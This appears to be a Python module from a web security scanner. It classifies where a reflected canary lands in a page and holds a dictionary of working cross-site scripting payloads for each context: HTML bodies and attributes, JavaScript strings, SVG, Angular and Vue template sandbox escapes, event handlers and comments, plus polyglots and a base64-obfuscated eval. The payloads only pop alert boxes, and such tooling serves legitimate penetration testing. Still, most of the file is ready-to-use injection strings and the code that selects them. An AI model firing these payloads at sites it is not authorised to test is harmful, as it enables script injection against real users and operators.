"""
XSS Modern Contexts - Context-aware payload selection.

Detects and exploits modern XSS contexts including:
- SVG contexts
- Template engines (Angular, Vue, React)
- Event handlers
- DOM-based sinks

Author: V-8 Security Research Team
"""

from enum import Enum
from typing import Dict, List, Optional
import re
import logging

logger = logging.getLogger(__name__)


class XSSContext(Enum):
    """XSS injection contexts."""
    HTML_BODY = "html_body"         # <div>INJECT</div>
    HTML_ATTRIBUTE = "html_attr"    # <div class="INJECT">
    HTML_ATTRIBUTE_UNQUOTED = "html_attr_unquoted"  # <div class=INJECT>
    JAVASCRIPT_STRING = "js_string"  # var x = "INJECT"
    JAVASCRIPT_BLOCK = "js_block"    # <script>INJECT</script>
    URL_PARAM = "url_param"          # href="javascript:INJECT"
    STYLE_BLOCK = "style_block"      # <style>INJECT</style>
    SVG_CONTEXT = "svg"              # <svg>INJECT</svg>
    TEMPLATE_ANGULAR = "angular"     # {{INJECT}}
    TEMPLATE_VUE = "vue"             # {{INJECT}} or v-html="INJECT"
    TEMPLATE_REACT = "react"         # dangerouslySetInnerHTML
    EVENT_HANDLER = "event"          # onload="INJECT"
    COMMENT = "comment"              # <!--INJECT-->
    UNKNOWN = "unknown"


# Context-specific payloads
CONTEXT_PAYLOADS: Dict[XSSContext, List[str]] = {
    XSSContext.HTML_BODY: [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src='javascript:alert(1)'>",
        "<marquee onstart=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<details ontoggle=alert(1) open>",
        "<math><mtext><a href='javascript:alert(1)'>click</a>",
    ],
    XSSContext.HTML_ATTRIBUTE: [
        '"><script>alert(1)</script>',
        '" onmouseover="alert(1)" x="',
        '" onfocus="alert(1)" autofocus x="',
        '" onclick="alert(1)" x="',
        "' onmouseover='alert(1)' x='",
        '" style="animation:x" onanimationstart=alert(1) x="',
    ],
    XSSContext.HTML_ATTRIBUTE_UNQUOTED: [
        ' onmouseover=alert(1) ',
        ' onfocus=alert(1) autofocus ',
        ' onclick=alert(1) ',
        ' onload=alert(1) ',
    ],
    XSSContext.JAVASCRIPT_STRING: [
        "';alert(1)//",
        '";alert(1)//',
        "\\';alert(1)//",
        '</script><script>alert(1)//',
        "${alert(1)}",
        "'+alert(1)+'",
    ],
    XSSContext.JAVASCRIPT_BLOCK: [
        "alert(1)",
        ";alert(1)//",
        "};alert(1)//",
        "*/alert(1)/*",
        "]-alert(1)-[",
    ],
    XSSContext.URL_PARAM: [
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "javascript:alert(document.domain)",
        "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
    ],
    XSSContext.SVG_CONTEXT: [
        "<svg><script>alert(1)</script></svg>",
        "<svg onload=alert(1)>",
        "<svg><animate onbegin=alert(1)>",
        "<svg><set onbegin=alert(1)>",
        '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text x="20" y="20">Click</text></a>',
        "<svg><foreignObject><iframe srcdoc='<script>alert(1)</script>'>",
        "<svg><use href='data:image/svg+xml,<svg id=\"x\" xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>#x'>",
    ],
    XSSContext.TEMPLATE_ANGULAR: [
        "{{constructor.constructor('alert(1)')()}}",
        "{{$eval.constructor('alert(1)')()}}",
        "{{[].pop.constructor('alert(1)')()}}",
        "{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//')}}",
        "{{toString.constructor.prototype.toString=toString.constructor.prototype.call;['a','alert(1)'].sort(toString.constructor)}}",
    ],
    XSSContext.TEMPLATE_VUE: [
        "{{constructor.constructor('alert(1)')()}}",
        "{{_c.constructor('alert(1)')()}}",
        "<div v-html=\"'<img src=x onerror=alert(1)>'\"></div>",
    ],
    XSSContext.TEMPLATE_REACT: [
        # React sandbox escapes (require specific conditions)
        "__proto__[innerHTML]=<img/src/onerror=alert(1)>",
    ],
    XSSContext.EVENT_HANDLER: [
        "alert(1)",
        "alert`1`",
        "alert(document.domain)",
        "confirm(1)",
        "prompt(1)",
        "eval(atob('YWxlcnQoMSk='))",  # Base64: alert(1)
    ],
    XSSContext.COMMENT: [
        "--><script>alert(1)</script><!--",
        "--><img src=x onerror=alert(1)><!--",
    ],
    XSSContext.UNKNOWN: [
        # Universal polyglots
        "'\"><script>alert(1)</script>",
        "'-alert(1)-'",
        "\"><img src=x onerror=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
        "<svg onload=alert(1)>",
    ],
}


class ContextDetector:
    """Detects XSS injection context from response."""
    
    # Patterns for context detection
    PATTERNS = {
        XSSContext.JAVASCRIPT_STRING: [
            re.compile(r'["\'].*CANARY.*["\']', re.I),
            re.compile(r'var\s+\w+\s*=\s*["\'].*CANARY', re.I),
        ],
        XSSContext.JAVASCRIPT_BLOCK: [
            re.compile(r'<script[^>]*>.*CANARY.*</script>', re.I | re.S),
        ],
        XSSContext.HTML_ATTRIBUTE: [
            re.compile(r'<[^>]+\s+\w+\s*=\s*["\'].*CANARY.*["\']', re.I),
        ],
        XSSContext.HTML_ATTRIBUTE_UNQUOTED: [
            re.compile(r'<[^>]+\s+\w+\s*=\s*CANARY[^"\'\s>]*', re.I),
        ],
        XSSContext.SVG_CONTEXT: [
            re.compile(r'<svg[^>]*>.*CANARY.*</svg>', re.I | re.S),
        ],
        XSSContext.TEMPLATE_ANGULAR: [
            re.compile(r'ng-app', re.I),
            re.compile(r'\{\{.*CANARY.*\}\}', re.I),
        ],
        XSSContext.TEMPLATE_VUE: [
            re.compile(r'v-model|v-bind|v-html', re.I),
        ],
        XSSContext.EVENT_HANDLER: [
            re.compile(r'on\w+\s*=\s*["\'].*CANARY', re.I),
        ],
        XSSContext.COMMENT: [
            re.compile(r'<!--.*CANARY.*-->', re.I | re.S),
        ],
        XSSContext.HTML_BODY: [
            re.compile(r'>.*CANARY.*<', re.I),
        ],
    }
    
    @classmethod
    def detect(cls, response_body: str, canary: str) -> List[XSSContext]:
        """Detect all applicable contexts for a canary in response."""
        contexts = []
        
        # Replace canary placeholder with actual value
        for context, patterns in cls.PATTERNS.items():
            for pattern in patterns:
                search_pattern = re.compile(pattern.pattern.replace('CANARY', re.escape(canary)), pattern.flags)
                if search_pattern.search(response_body):
                    contexts.append(context)
                    break
        
        # Default to unknown if no specific context found
        if not contexts and canary in response_body:
            contexts.append(XSSContext.UNKNOWN)
        
        return contexts
    
    @classmethod
    def get_payloads_for_contexts(cls, contexts: List[XSSContext], max_per_context: int = 5) -> List[str]:
        """Get payloads optimized for detected contexts."""
        payloads = []
        seen = set()
        
        for context in contexts:
            context_payloads = CONTEXT_PAYLOADS.get(context, CONTEXT_PAYLOADS[XSSContext.UNKNOWN])
            for p in context_payloads[:max_per_context]:
                if p not in seen:
                    seen.add(p)
                    payloads.append(p)
        
        return payloads


def get_context_detector() -> ContextDetector:
    """Get context detector instance."""
    return ContextDetector()


__all__ = [
    'XSSContext',
    'CONTEXT_PAYLOADS', 
    'ContextDetector',
    'get_context_detector'
]
